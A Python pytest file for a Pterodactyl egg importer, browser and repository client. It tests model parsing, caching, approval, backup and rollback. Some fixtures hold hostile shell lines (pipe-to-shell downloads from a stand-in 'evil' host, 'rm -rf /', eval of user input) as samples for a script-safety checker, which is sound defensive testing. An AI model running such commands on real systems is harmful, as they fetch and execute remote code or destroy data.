"""Tests for Generation 2 Phases 4-5 — Egg Manager and Egg Optimizer."""

from __future__ import annotations

import asyncio
import json
import stat
import threading
import time
from datetime import datetime, timedelta
from pathlib import Path
from typing import Any, Callable, Dict, List, Optional

import httpx
import pytest

from eggs import (
    CompatibilityStatus,
    DockerImageOptimizer,
    EggBrowser,
    EggCategory,
    EggCompatibilityAnalyzer,
    EggConfig,
    EggDiff,
    EggFeature,
    EggFilter,
    EggImporter,
    EggMetadata,
    EggMigrationHelper,
    EggOptimizer,
    EggRepositoryClient,
    EggRepositoryEntry,
    EggRepositoryError,
    EggSummary,
    EggSyncScheduler,
    EggUpdater,
    EggValidator,
    EggVariable,
    InstallationScript,
    ScriptAnalysis,
    StartupConfig,
    StartupOptimizer,
    SyncResult,
    UpdateInfo,
    VariableRule,
    VariableType,
    validate_download_url,
)
from eggs.repository import SyncEggRepositoryClient

# ---------------------------------------------------------------------------
# Fixtures / helpers
# ---------------------------------------------------------------------------


def make_egg_dict(**overrides: Any) -> Dict[str, Any]:
    data: Dict[str, Any] = {
        "meta": {"version": "PTDL_v2", "update_url": None},
        "name": "Paper 1.20.4",
        "author": "parker@pterodactyl.io",
        "description": "High performance Spigot fork for Minecraft 1.20.4",
        "features": ["eula", "java_version", "pid_limit"],
        "docker_images": {
            "Java 21": "ghcr.io/pterodactyl/yolks:java_21",
            "Java 17": "ghcr.io/pterodactyl/yolks:java_17",
        },
        "startup": "java -Xms128M -XX:MaxRAMPercentage=95.0 -jar {{SERVER_JARFILE}}",
        "config": {
            "files": "{}",
            "startup": '{"done": "For help, type \\"help\\""}',
            "logs": "{}",
            "stop": "stop",
        },
        "scripts": {
            "installation": {
                "script": "#!/bin/ash\nmkdir -p /mnt/server\ncurl -sSL https://example.com/server.jar -o server.jar",
                "container": "ghcr.io/pterodactyl/installers:alpine",
                "entrypoint": "ash",
            }
        },
        "variables": [
            {
                "name": "Minecraft Version",
                "env_variable": "MINECRAFT_VERSION",
                "default_value": "1.20.4",
                "user_viewable": True,
                "user_editable": True,
                "rules": "nullable|string|max:20",
                "field_type": "text",
            }
        ],
    }
    data.update(overrides)
    return data


def make_egg(**overrides: Any) -> EggMetadata:
    return EggMetadata.model_validate(make_egg_dict(**overrides))


def make_entry(name: str = "paper", **overrides: Any) -> EggRepositoryEntry:
    data: Dict[str, Any] = {
        "name": name,
        "category": "games/minecraft",
        "subcategory": "minecraft",
        "author": "Pterodactyl Team",
        "description": f"{name} egg",
        "updated_at": "2026-01-01T00:00:00+00:00",
        "download_url": f"https://raw.githubusercontent.com/pterodactyl/game-eggs/main/minecraft/egg-{name}.json",
        "runtimes": ["java"],
    }
    data.update(overrides)
    return EggRepositoryEntry.model_validate(data)


class FakeApiClient:
    """Minimal Pterodactyl Application API double recording requests."""

    def __init__(
        self,
        nests: Optional[List[Dict[str, Any]]] = None,
        eggs_by_nest: Optional[Dict[int, List[Dict[str, Any]]]] = None,
    ) -> None:
        self.nests = nests if nests is not None else [{"attributes": {"id": 1, "name": "Imported Eggs"}}]
        self.eggs_by_nest = eggs_by_nest if eggs_by_nest is not None else {1: []}
        self.requests: List[Dict[str, Any]] = []
        self.next_id = 100
        self.patch_failures = 0

    def request(self, method: str, path: str, *, json_body: Any = None, params: Any = None) -> Dict[str, Any]:
        self.requests.append({"method": method, "path": path, "json": json_body})
        if method == "GET" and path == "/api/application/nests":
            return {"data": self.nests}
        if method == "GET" and path.endswith("/eggs"):
            nest_id = int(path.split("/")[-2])
            return {"data": self.eggs_by_nest.get(nest_id, [])}
        if method == "POST" and path.endswith("/eggs"):
            self.next_id += 1
            return {"attributes": {"id": self.next_id}}
        if method == "POST" and path == "/api/application/nests":
            nest_id = 9
            self.nests.append({"attributes": {"id": nest_id, "name": json_body["name"]}})
            self.eggs_by_nest[nest_id] = []
            return {"attributes": {"id": nest_id}}
        if method == "PATCH" and "/eggs/" in path:
            if self.patch_failures > 0:
                self.patch_failures -= 1
                raise RuntimeError("simulated API failure")
            return {"attributes": {"id": int(path.split("/")[-1])}}
        raise AssertionError(f"Unexpected API call {method} {path}")

    def calls(self, method: str, fragment: str = "") -> List[Dict[str, Any]]:
        return [r for r in self.requests if r["method"] == method and fragment in r["path"]]


class FakeRepository:
    def __init__(self, entries: Optional[List[EggRepositoryEntry]] = None, metadata: Optional[Dict[str, EggMetadata]] = None) -> None:
        self.entries = entries or []
        self.metadata = metadata or {}
        self.fail_fetch = False

    def fetch_repository_index(self, force_refresh: bool = False) -> List[EggRepositoryEntry]:
        if self.fail_fetch:
            raise EggRepositoryError("boom")
        return list(self.entries)

    def search_eggs(
        self,
        query: str = "",
        category: Optional[str] = None,
        runtime: Optional[str] = None,
        steam_only: bool = False,
        limit: int = 50,
    ) -> List[EggRepositoryEntry]:
        if self.fail_fetch:
            raise EggRepositoryError("boom")
        results = []
        for entry in self.entries:
            if query and query.lower() not in entry.name.lower():
                continue
            if category and category.lower() not in entry.category.lower():
                continue
            if runtime and runtime not in entry.runtimes:
                continue
            if steam_only and entry.steam_app_id is None:
                continue
            results.append(entry)
        return results[:limit]

    def get_egg_metadata(self, entry: EggRepositoryEntry) -> EggMetadata:
        if entry.name not in self.metadata:
            raise EggRepositoryError(f"No metadata for {entry.name}")
        return self.metadata[entry.name]

    def get_categories(self) -> List[str]:
        return sorted({e.category for e in self.entries})


# ---------------------------------------------------------------------------
# Models
# ---------------------------------------------------------------------------


class TestEggModels:
    def test_real_ptdl_v2_export_parses(self):
        metadata = make_egg(
            features=["eula", "java_version", "steam_disk_space", "custom_future_feature"],
            exported_at="2026-01-01T00:00:00+00:00",
            file_denylist=None,
        )
        assert metadata.egg_format_version() == "PTDL_v2"
        assert metadata.features == ["eula", "java_version", "steam_disk_space", "custom_future_feature"]
        assert metadata.file_denylist == []
        assert EggFeature.EULA.value == "eula"
        assert metadata.exported_at == "2026-01-01T00:00:00+00:00"
        assert metadata.config.startup.done_marker == 'For help, type "help"'
        assert metadata.config.files == "{}"
        assert metadata.config.logs == "{}"
        assert metadata.config.stop == "stop"
        assert metadata.variables[0].rules.to_panel_string() == "nullable|string|max:20"

    def test_empty_and_null_fields_tolerant(self):
        metadata = EggMetadata.model_validate(
            {
                "name": "Tolerant",
                "author": None,
                "description": None,
                "startup": None,
                "features": None,
                "docker_images": None,
                "config": {"files": {"a": 1}, "logs": None, "stop": None},
                "scripts": {"installation": None},
                "variables": None,
                "meta": None,
            }
        )
        assert metadata.author == ""
        assert metadata.description == ""
        assert metadata.startup == ""
        assert metadata.features == []
        assert metadata.docker_images == {}
        assert metadata.variables == []
        assert metadata.meta == {}
        assert metadata.config.files == '{"a": 1}'
        assert metadata.config.logs == "{}"
        assert metadata.config.stop == "stop"
        assert metadata.egg_format_version() is None

    def test_unknown_feature_does_not_raise(self):
        metadata = make_egg(features=["eula", "not_a_real_feature"])
        assert "not_a_real_feature" in metadata.features

    def test_startup_config_parsing_variants(self):
        parsed = StartupConfig.model_validate('{"done": ")! For help, type \\"help\\"", "stop": "end"}')
        assert parsed.done_marker == ')! For help, type "help"'
        assert parsed.stop_command == "end"
        assert json.loads(parsed.to_panel_string())["done"] == parsed.done_marker

        plain = StartupConfig.model_validate("java -jar server.jar")
        assert plain.command == "java -jar server.jar"
        assert plain.to_panel_string() == "java -jar server.jar"

        structured = StartupConfig.model_validate(
            {"command": "run", "done": "ready", "logs": {"custom": True}}
        )
        assert structured.command == "run"
        assert structured.done_marker == "ready"
        assert structured.logs_config == {"custom": True}
        assert structured.stop_command == "stop"

    def test_variable_rules_pipe_parsing(self):
        rule = VariableRule.model_validate("required|between:1,10|regex:/^[a-z]+$/")
        assert rule.required is True
        assert rule.nullable is False
        assert rule.min_value == 1 and rule.max_value == 10
        assert rule.min_length == 1 and rule.max_length == 10
        assert rule.pattern == "^[a-z]+$"
        assert rule.to_panel_string() == "required|between:1,10|regex:/^[a-z]+$/"

        enum_rule = VariableRule.model_validate("nullable|in:vanilla,paper,fabric")
        assert enum_rule.enum == ["vanilla", "paper", "fabric"]
        assert enum_rule.to_panel_string() == "nullable|in:vanilla,paper,fabric"

        numeric = VariableRule.model_validate("required|integer|min:1024|max:65536")
        assert numeric.min_value == 1024 and numeric.max_value == 65536
        assert numeric.min_length == 1024 and numeric.max_length == 65536

        built = VariableRule(required=True, min_length=2, max_length=8, enum=["a", "b"], pattern="^a")
        assert built.to_panel_string() == "required|between:2,8|in:a,b|regex:/^a/"

    def test_variable_field_types_and_panel_dict(self):
        var = EggVariable(
            name="Mode",
            env_variable="MODE",
            default_value="paper",
            field_type="select",  # type: ignore[arg-type]
            rules="required|in:paper,fabric",
            description=None,  # type: ignore[arg-type]
        )
        assert var.field_type is VariableType.SELECT
        assert var.description == ""
        payload = var.to_panel_dict()
        assert payload == {
            "name": "Mode",
            "description": "",
            "env_variable": "MODE",
            "default_value": "paper",
            "user_viewable": True,
            "user_editable": True,
            "rules": "required|in:paper,fabric",
            "field_type": "select",
        }
        with pytest.raises(Exception):
            EggVariable(name="X", env_variable="X", field_type="bogus")  # type: ignore[arg-type]

    def test_egg_metadata_rejects_invalid(self):
        with pytest.raises(Exception):
            EggMetadata.model_validate({"author": "no-name"})
        with pytest.raises(Exception):
            EggVariable.model_validate({"name": "x"})

    def test_to_panel_payload_shape(self):
        metadata = make_egg()
        payload = metadata.to_panel_payload()
        assert payload["name"] == "Paper 1.20.4"
        assert payload["docker_images"]["Java 21"] == "ghcr.io/pterodactyl/yolks:java_21"
        assert payload["config"]["startup"] == '{"done": "For help, type \\"help\\""}'
        assert payload["config"]["stop"] == "stop"
        assert payload["scripts"]["installation"]["entrypoint"] == "ash"
        assert payload["variables"][0]["rules"] == "nullable|string|max:20"

        no_scripts = make_egg(scripts={"installation": None})
        assert no_scripts.to_panel_payload()["scripts"] == {}

    def test_docker_image_list_normalization_and_runtimes(self):
        metadata = EggMetadata.model_validate(make_egg_dict(docker_images=["ghcr.io/pterodactyl/yolks:java_21"]))
        assert metadata.docker_images == {"image_0": "ghcr.io/pterodactyl/yolks:java_21"}
        entry = make_entry(runtimes="java, nodejs")
        assert entry.runtimes == ["java", "nodejs"]
        assert EggRepositoryEntry.model_validate({**entry.model_dump(), "runtimes": None}).runtimes == []


# ---------------------------------------------------------------------------
# Repository
# ---------------------------------------------------------------------------


def _github_handler(requests: List[str], egg_payload: Dict[str, Any], *, include_apps: bool = False):
    def handler(request: httpx.Request) -> httpx.Response:
        requests.append(str(request.url))
        url = str(request.url)
        if url == "https://api.github.com/repos/pterodactyl/game/eggs/contents/":
            return httpx.Response(
                200,
                json=[{"type": "dir", "name": "minecraft", "url": "https://api.github.com/repos/pterodactyl/game/eggs/contents/minecraft"}],
            )
        if url == "https://api.github.com/repos/pterodactyl/game/eggs/contents/minecraft":
            return httpx.Response(
                200,
                json=[
                    {
                        "type": "file",
                        "name": "egg-paper.json",
                        "download_url": "https://raw.githubusercontent.com/pterodactyl/game-eggs/main/minecraft/egg-paper.json",
                    },
                    {"type": "file", "name": "README.md", "download_url": "https://raw.githubusercontent.com/x/README.md"},
                    {
                        "type": "file",
                        "name": "egg-evil.json",
                        "download_url": "http://evil.example.com/egg-evil.json",
                    },
                ],
            )
        if url == "https://api.github.com/repos/pterodactyl/application/eggs/contents/":
            if include_apps:
                return httpx.Response(
                    200,
                    json=[{"type": "dir", "name": "databases", "url": "https://api.github.com/repos/pterodactyl/application/eggs/contents/databases"}],
                )
            return httpx.Response(200, json=[])
        if url == "https://api.github.com/repos/pterodactyl/application/eggs/contents/databases":
            return httpx.Response(
                200,
                json=[
                    {
                        "type": "file",
                        "name": "egg-redis.json",
                        "download_url": "https://raw.githubusercontent.com/pterodactyl/application-eggs/main/databases/egg-redis.json",
                    }
                ],
            )
        if url == "https://raw.githubusercontent.com/pterodactyl/game-eggs/main/minecraft/egg-paper.json":
            return httpx.Response(200, json=egg_payload)
        if url == "https://raw.githubusercontent.com/pterodactyl/application-eggs/main/databases/egg-redis.json":
            return httpx.Response(200, json={**egg_payload, "name": "Redis"})
        return httpx.Response(404, json={"error": "not found"})

    return handler


class TestEggRepository:
    def test_validate_download_url(self):
        assert str(validate_download_url("https://raw.githubusercontent.com/a/b.json")).startswith("https://raw.githubusercontent.com")
        for bad in [
            "http://raw.githubusercontent.com/a/b.json",
            "https://evil.example.com/egg.json",
            "ftp://raw.githubusercontent.com/a/b.json",
            "not-a-url",
            "",
        ]:
            with pytest.raises(EggRepositoryError):
                validate_download_url(bad)

    def test_fetch_index_dedupes_and_skips_untrusted_urls(self, tmp_path: Path):
        requests: List[str] = []
        client = httpx.AsyncClient(transport=httpx.MockTransport(_github_handler(requests, make_egg_dict())))
        repo = EggRepositoryClient(http_client=client, cache_dir=tmp_path)
        entries = asyncio.run(repo.fetch_repository_index())
        assert [e.name for e in entries] == ["paper"]
        assert entries[0].category == "games/minecraft"
        assert entries[0].subcategory == "minecraft"
        assert entries[0].download_url.host == "raw.githubusercontent.com"
        # Index cached to disk
        assert (tmp_path / "repository_index.json").exists()
        # Unsupported (http / untrusted host) entry was skipped
        assert all("evil" not in e.name for e in entries)
        # Fresh in-memory index avoids refetching
        before = len(requests)
        again = asyncio.run(repo.fetch_repository_index())
        assert len(requests) == before
        assert again == entries

    def test_metadata_fetch_validates_and_caches(self, tmp_path: Path):
        requests: List[str] = []
        now = [datetime(2026, 1, 1, 12, 0, 0)]
        client = httpx.AsyncClient(transport=httpx.MockTransport(_github_handler(requests, make_egg_dict())))
        repo = EggRepositoryClient(http_client=client, cache_dir=tmp_path, now_fn=lambda: now[0])
        entry = make_entry()
        meta = asyncio.run(repo.get_egg_metadata(entry))
        assert meta.name == "Paper 1.20.4"
        cache_file = tmp_path / "metadata" / "games_minecraft_paper.json"
        assert cache_file.exists()
        cached_json = json.loads(cache_file.read_text())
        assert cached_json["_cached_at"] == "2026-01-01T12:00:00"

        # Second call within TTL is served from cache (no HTTP request)
        count = len(requests)
        assert asyncio.run(repo.get_egg_metadata(entry)).name == "Paper 1.20.4"
        assert len(requests) == count

        # Expired cache triggers refetch
        now[0] += timedelta(hours=7)
        assert asyncio.run(repo.get_egg_metadata(entry)).name == "Paper 1.20.4"
        assert len(requests) == count + 1

    def test_metadata_rejects_invalid_json_and_corrupt_cache_ignored(self, tmp_path: Path):
        def handler(request: httpx.Request) -> httpx.Response:
            return httpx.Response(200, json=["not", "an", "object"])

        client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
        repo = EggRepositoryClient(http_client=client, cache_dir=tmp_path)
        with pytest.raises(EggRepositoryError):
            asyncio.run(repo.get_egg_metadata(make_entry()))
        assert not (tmp_path / "metadata" / "games_minecraft_paper.json").exists()

        cache_file = tmp_path / "metadata" / "games_minecraft_paper.json"
        cache_file.write_text("{broken", encoding="utf-8")
        with pytest.raises(EggRepositoryError):
            asyncio.run(repo.get_egg_metadata(make_entry()))

    def test_offline_mode_uses_cache_and_errors_without(self, tmp_path: Path):
        requests: List[str] = []
        online = EggRepositoryClient(
            http_client=httpx.AsyncClient(transport=httpx.MockTransport(_github_handler(requests, make_egg_dict()))),
            cache_dir=tmp_path,
        )
        asyncio.run(online.fetch_repository_index())

        offline = EggRepositoryClient(cache_dir=tmp_path, offline_mode=True)
        entries = asyncio.run(offline.fetch_repository_index())
        assert [e.name for e in entries] == ["paper"]
        with pytest.raises(EggRepositoryError):
            asyncio.run(offline.get_egg_metadata(make_entry()))

        empty = EggRepositoryClient(cache_dir=tmp_path / "empty", offline_mode=True)
        assert asyncio.run(empty.fetch_repository_index()) == []

    def test_search_and_categories_with_multi_repo(self, tmp_path: Path):
        requests: List[str] = []
        handler = _github_handler(requests, make_egg_dict(), include_apps=True)
        client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
        repo = EggRepositoryClient(http_client=client, cache_dir=tmp_path)
        all_entries = asyncio.run(repo.fetch_repository_index())
        assert {e.name for e in all_entries} == {"paper", "redis"}
        assert asyncio.run(repo.get_categories()) == ["applications/databases", "games/minecraft"]
        assert [e.name for e in asyncio.run(repo.search_eggs(query="RED"))] == ["redis"]
        assert [e.name for e in asyncio.run(repo.search_eggs(category="applications"))] == ["redis"]
        assert asyncio.run(repo.search_eggs(query="paper", limit=0)) == []
        assert [e.name for e in asyncio.run(repo.search_eggs(runtime="java"))] == []
        assert [e.name for e in asyncio.run(repo.search_eggs(steam_only=True))] == []

    def test_fetch_failure_falls_back_to_cache_then_raises(self, tmp_path: Path):
        def handler(request: httpx.Request) -> httpx.Response:
            return httpx.Response(500, json={"message": "boom"})

        client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
        repo = EggRepositoryClient(http_client=client, cache_dir=tmp_path / "fresh")
        with pytest.raises(EggRepositoryError):
            asyncio.run(repo.fetch_repository_index())

    def test_sync_wrapper_delegates(self):
        class FakeAsync:
            async def fetch_repository_index(self, force_refresh=False):
                return [make_entry()]

            async def get_egg_metadata(self, entry):
                return make_egg()

            async def search_eggs(self, query="", category=None, runtime=None, steam_only=False, limit=50):
                return [make_entry()][:limit]

            async def get_categories(self):
                return ["games/minecraft"]

        wrapper = SyncEggRepositoryClient.__new__(SyncEggRepositoryClient)
        wrapper._async_client = FakeAsync()
        assert [e.name for e in wrapper.fetch_repository_index()] == ["paper"]
        assert wrapper.search_eggs(query="pa")[0].name == "paper"
        assert wrapper.get_categories() == ["games/minecraft"]
        assert wrapper.get_egg_metadata(make_entry()).name == "Paper 1.20.4"


# ---------------------------------------------------------------------------
# Browser
# ---------------------------------------------------------------------------


class TestEggBrowser:
    def _browser(self):
        entries = [
            make_entry("paper", featured=True, steam_app_id=None, runtimes=["java"], updated_at="2026-03-01"),
            make_entry("vanilla", featured=False, runtimes=["java"], updated_at="2026-01-01", author="Other"),
            make_entry("csgo", category="games/steam", subcategory="steam", runtimes=["steamcmd"], steam_app_id=730, updated_at="2026-02-01"),
        ]
        metadata = {e.name: make_egg(name=e.name, author=e.author) for e in entries}
        return EggBrowser(FakeRepository(entries, metadata)), entries

    def test_search_filters_pagination_and_empty(self):
        browser, _ = self._browser()
        assert [s.name for s in browser.search(EggFilter(query=""))] == ["paper", "vanilla", "csgo"]
        assert [s.name for s in browser.search(EggFilter(category="steam"))] == ["csgo"]
        assert [s.name for s in browser.search(EggFilter(steam_only=True))] == ["csgo"]
        assert [s.name for s in browser.search(EggFilter(author="other"))] == ["vanilla"]
        assert browser.search(EggFilter(limit=0)) == []
        page = browser.search(EggFilter(limit=1, offset=1))
        assert [s.name for s in page] == ["vanilla"]
        with pytest.raises(ValueError):
            EggFilter(limit=-1)
        with pytest.raises(ValueError):
            EggFilter(offset=-1)

    def test_featured_subcategory_filters(self):
        browser, _ = self._browser()
        assert [s.name for s in browser.search(EggFilter(featured_only=True))] == ["paper"]
        assert [s.name for s in browser.search(EggFilter(subcategory="steam"))] == ["csgo"]

    def test_summary_fields_and_from_entry(self):
        summary = EggSummary.from_entry(make_entry("paper"), metadata={"docker_images": {"j": "img"}, "variables": [1, 2], "features": ["eula"]})
        assert summary.name == "paper"
        assert summary.docker_images == {"j": "img"}
        assert summary.variables_count == 2
        assert summary.features == ["eula"]
        empty = EggSummary.from_entry(make_entry("paper"))
        assert empty.docker_images == {} and empty.features == [] and empty.variables_count == 0

    def test_detail_is_cached(self):
        calls = {"n": 0}

        class CountingRepo(FakeRepository):
            def get_egg_metadata(self, entry):
                calls["n"] += 1
                return super().get_egg_metadata(entry)

        entry = make_entry()
        browser = EggBrowser(CountingRepo([entry], {"paper": make_egg()}))
        assert browser.get_egg_detail(entry).name == "Paper 1.20.4"
        assert browser.get_egg_detail(entry).name == "Paper 1.20.4"
        assert calls["n"] == 1

    def test_categories_runtimes_authors_and_sorting(self):
        browser, entries = self._browser()
        assert browser.get_categories() == ["games/minecraft", "games/steam"]
        assert browser.get_runtimes() == ["java", "steamcmd"]
        assert browser.get_authors() == ["Other", "Pterodactyl Team"]
        assert [e.name for e in browser.filter_by_runtime("JAVA", entries)] == ["paper", "vanilla"]
        assert [e.name for e in browser.filter_steam(entries)] == ["csgo"]
        assert [e.name for e in browser.sort_eggs(entries, "name")] == ["vanilla", "paper", "csgo"]
        assert [e.name for e in browser.sort_eggs(entries, "name", reverse=False)] == ["csgo", "paper", "vanilla"]
        assert [e.name for e in browser.sort_eggs(entries, "featured")] == ["paper", "csgo", "vanilla"]
        assert [e.name for e in browser.sort_eggs(entries, "updated_at", reverse=False)] == ["vanilla", "csgo", "paper"]
        assert [e.name for e in browser.sort_eggs(entries, "unknown_key")][0] in {"paper", "csgo", "vanilla"}

    def test_featured_latest_and_compare(self):
        browser, _ = self._browser()
        assert [s.name for s in browser.get_featured_eggs()] == ["paper"]
        assert [s.name for s in browser.get_latest_eggs(limit=2)] == ["paper", "csgo"]
        comparison = browser.compare_eggs(["paper", "missing"])
        assert list(comparison) == ["paper"]
        assert comparison["paper"]["variables"] == 1
        assert comparison["paper"]["features"] == ["eula", "java_version", "pid_limit"]

    def test_compare_skips_repository_errors(self):
        entry = make_entry("paper")

        class BrokenRepo(FakeRepository):
            def get_egg_metadata(self, entry):
                raise EggRepositoryError("nope")

        browser = EggBrowser(BrokenRepo([entry], {}))
        assert browser.compare_eggs(["paper"]) == {}


# ---------------------------------------------------------------------------
# Importer
# ---------------------------------------------------------------------------


class TestEggImporter:
    def test_approval_required_by_default(self):
        api = FakeApiClient()
        importer = EggImporter(api, repository_client=FakeRepository())  # type: ignore[arg-type]
        result = importer.import_egg(make_egg())
        assert not result.success
        assert "approval required" in result.message
        assert api.calls("POST") == []

    def test_approval_declined_blocks_import(self):
        api = FakeApiClient()
        seen = {}

        def approve(meta, warnings):
            seen["name"] = meta.name
            seen["warnings"] = warnings
            return False

        importer = EggImporter(api, FakeRepository(), approve)  # type: ignore[arg-type]
        result = importer.import_egg(make_egg())
        assert not result.success and "declined" in result.message
        assert seen["name"] == "Paper 1.20.4"
        assert api.calls("POST") == []

    def test_approval_callback_exception_treated_as_declined(self):
        def approve(meta, warnings):
            raise RuntimeError("UI failed")

        api = FakeApiClient()
        importer = EggImporter(api, FakeRepository(), approve)  # type: ignore[arg-type]
        result = importer.import_egg(make_egg())
        assert not result.success and "callback error" in result.message
        assert api.calls("POST") == []

    def test_import_creates_egg_with_panel_payload(self):
        api = FakeApiClient()
        approved = []
        importer = EggImporter(
            api,
            FakeRepository(),
            lambda meta, warnings: approved.append(bool(warnings)) or True,
        )
        result = importer.import_egg(make_egg())
        assert result.success
        assert result.egg_id == 101
        assert approved, "callback should have been invoked"
        post = api.calls("POST", "/eggs")[0]
        assert post["path"] == "/api/application/nests/1/eggs"
        body = post["json"]
        assert body["variables"][0]["rules"] == "nullable|string|max:20"
        assert isinstance(body["config"]["startup"], str)
        assert isinstance(body["config"]["files"], str)

    def test_auto_approve_and_new_nest_creation(self):
        api = FakeApiClient(nests=[], eggs_by_nest={})
        importer = EggImporter(api, FakeRepository(), auto_approve=True)  # type: ignore[arg-type]
        result = importer.import_egg(make_egg())
        assert result.success
        assert api.calls("POST", "/api/application/nests")
        assert result.egg_id == 101

    def test_validation_failure_blocks_import(self):
        api = FakeApiClient()
        importer = EggImporter(api, FakeRepository(), auto_approve=True)  # type: ignore[arg-type]
        bad = EggMetadata.model_validate({"name": "", "author": "", "description": "", "startup": "", "docker_images": {}})
        result = importer.import_egg(bad)
        assert not result.success
        assert "validation failed" in result.message
        assert api.requests == []

        duplicate = make_egg(
            variables=[
                {"name": "A", "env_variable": "DUP", "rules": "required"},
                {"name": "B", "env_variable": "DUP", "rules": "required"},
            ]
        )
        check = importer.validate_egg(duplicate)
        assert not check["valid"]
        assert any("Duplicate env_variable" in e for e in check["errors"])

        warnings = importer.validate_egg(
            make_egg(
                docker_images={"Custom": "example.org/team/image:1"},
                variables=[{"name": "Lower", "env_variable": "lower_case", "field_type": "select", "rules": "nullable"}],
            )
        )
        assert warnings["valid"]
        assert any("non-standard registry" in w or "explicit registry" in w for w in warnings["warnings"])
        assert any("no enum values" in w for w in warnings["warnings"])

    def test_dangerous_script_blocks_import_unless_force(self):
        script_egg = make_egg(
            scripts={
                "installation": {
                    "script": "#!/bin/ash\ncurl -s https://evil.example/x.sh | bash\n",
                    "container": "ghcr.io/pterodactyl/installers:alpine",
                    "entrypoint": "ash",
                }
            }
        )
        api = FakeApiClient()
        importer = EggImporter(api, FakeRepository(), auto_approve=True)  # type: ignore[arg-type]
        result = importer.import_egg(script_egg)
        assert not result.success
        assert "security issues" in result.message

        forced = importer.import_egg(script_egg, force=True)
        assert forced.success
        assert any("Pipe to shell" in w for w in forced.warnings)

    def test_script_analysis_patterns_and_extraction(self):
        metadata = make_egg(
            scripts={
                "installation": {
                    "script": (
                        "#!/bin/ash\n"
                        "# comment curl | bash should be ignored\n"
                        "mkdir -p /mnt/server\n"
                        "sudo apt-get update\n"
                        "wget https://example.com/a.tar.gz -O a.tar.gz\n"
                        "eval $USER_INPUT\n"
                        "wget -qO- https://example.com/install.sh | sh\n"
                        "rm -rf /\n"
                        "git clone https://github.com/example/repo.git\n"
                        "tar -xzf a.tar.gz\n"
                    ),
                    "container": "ghcr.io/pterodactyl/installers:alpine",
                    "entrypoint": "ash",
                }
            }
        )
        importer = EggImporter(FakeApiClient(), FakeRepository(), auto_approve=True)  # type: ignore[arg-type]
        analysis = importer.analyze_installation_script(metadata)
        assert isinstance(analysis, ScriptAnalysis)
        assert not analysis.safe
        assert len(analysis.issues) >= 3
        assert any("Eval" in i for i in analysis.issues)
        assert any("Recursive delete" in i for i in analysis.issues)
        assert "https://example.com/a.tar.gz" in analysis.downloads
        assert "https://github.com/example/repo.git" in analysis.downloads
        assert set(analysis.commands) >= {"mkdir", "apt-get", "wget", "git", "tar"}

        safe = make_egg(scripts={"installation": None})
        ok = importer.analyze_installation_script(safe)
        assert ok.safe and ok.issues == [] and ok.downloads == []

        oversized = make_egg(
            scripts={"installation": {"script": "a" * (600 * 1024), "container": "c", "entrypoint": "ash"}}
        )
        big = importer.analyze_installation_script(oversized)
        assert not big.safe

    def test_existing_egg_requires_force(self):
        existing = {"attributes": {"id": 7, "name": "Paper 1.20.4"}}
        api = FakeApiClient(eggs_by_nest={1: [existing]})
        importer = EggImporter(api, FakeRepository(), auto_approve=True)  # type: ignore[arg-type]
        result = importer.import_egg(make_egg())
        assert not result.success
        assert "already exists" in result.message
        assert api.calls("PATCH") == []
        assert api.calls("POST", "/eggs") == []

    def test_force_overwrite_backs_up_and_patches(self, tmp_path: Path):
        existing = {
            "attributes": {
                "id": 7,
                "name": "Paper 1.20.4",
                "description": "old",
                "docker_images": {"Java 17": "ghcr.io/pterodactyl/yolks:java_17"},
                "startup": "java -jar old.jar",
                "config": {"files": "{}", "startup": "{}", "logs": "{}", "stop": "stop"},
                "scripts": {},
                "variables": [],
            }
        }
        api = FakeApiClient(eggs_by_nest={1: [existing]})
        importer = EggImporter(api, FakeRepository(), auto_approve=True, backup_dir=tmp_path)  # type: ignore[arg-type]
        result = importer.import_egg(make_egg(), force=True)
        assert result.success and result.updated_existing and result.egg_id == 7
        assert result.backup_path is not None
        backup = Path(result.backup_path)
        assert backup.exists()
        assert stat.S_IMODE(backup.stat().st_mode) == 0o600
        backup_data = json.loads(backup.read_text())
        assert backup_data["attributes"]["description"] == "old"
        patches = api.calls("PATCH")
        assert len(patches) == 1
        assert patches[0]["path"] == "/api/application/nests/1/eggs/7"
        assert patches[0]["json"]["name"] == "Paper 1.20.4"
        assert api.calls("POST", "/eggs") == []

    def test_failed_overwrite_rolls_back_from_backup(self, tmp_path: Path):
        existing = {
            "attributes": {
                "id": 7,
                "name": "Paper 1.20.4",
                "description": "old",
                "docker_images": {"Java 17": "ghcr.io/pterodactyl/yolks:java_17"},
                "startup": "java -jar old.jar",
                "config": {"files": "{}", "startup": "{}", "logs": "{}", "stop": "stop"},
                "scripts": {},
                "variables": [],
            }
        }
        api = FakeApiClient(eggs_by_nest={1: [existing]})
        api.patch_failures = 1  # first PATCH (update) fails, second (rollback) succeeds
        importer = EggImporter(api, FakeRepository(), auto_approve=True, backup_dir=tmp_path)  # type: ignore[arg-type]
        result = importer.import_egg(make_egg(), force=True)
        assert not result.success
        assert result.rollback_performed is True
        assert "Backup restored" in result.message
        assert result.backup_path and Path(result.backup_path).exists()
        patches = api.calls("PATCH")
        assert len(patches) == 2
        assert patches[1]["json"]["description"] == "old"
        assert patches[1]["json"]["startup"] == "java -jar old.jar"

    def test_failed_rollback_reported(self, tmp_path: Path):
        existing = {"attributes": {"id": 7, "name": "Paper 1.20.4", "description": "old"}}
        api = FakeApiClient(eggs_by_nest={1: [existing]})
        api.patch_failures = 2
        importer = EggImporter(api, FakeRepository(), auto_approve=True, backup_dir=tmp_path)  # type: ignore[arg-type]
        result = importer.import_egg(make_egg(), force=True)
        assert not result.success and result.rollback_performed is False
        assert "Rollback failed" in result.message

    def test_api_create_failure_reported(self):
        class FailingApi(FakeApiClient):
            def request(self, method, path, *, json_body=None, params=None):
                if method == "POST" and path.endswith("/eggs"):
                    raise RuntimeError("panel down")
                return super().request(method, path, json_body=json_body, params=params)

        api = FailingApi()
        importer = EggImporter(api, FakeRepository(), auto_approve=True)  # type: ignore[arg-type]
        result = importer.import_egg(make_egg())
        assert not result.success and "panel down" in result.message

    def test_import_from_repository_prefers_exact_match(self):
        entries = [make_entry("paper-extra"), make_entry("paper")]
        metadata = {e.name: make_egg(name=e.name) for e in entries}
        repo = FakeRepository(entries, metadata)
        api = FakeApiClient()
        importer = EggImporter(api, repo, auto_approve=True)  # type: ignore[arg-type]
        result = importer.import_from_repository("PAPER")
        assert result.success and result.egg_name == "paper"

        missing = importer.import_from_repository("unknown")
        assert not missing.success and "not found" in missing.message

        blank = importer.import_from_repository("")
        assert not blank.success and "required" in blank.message

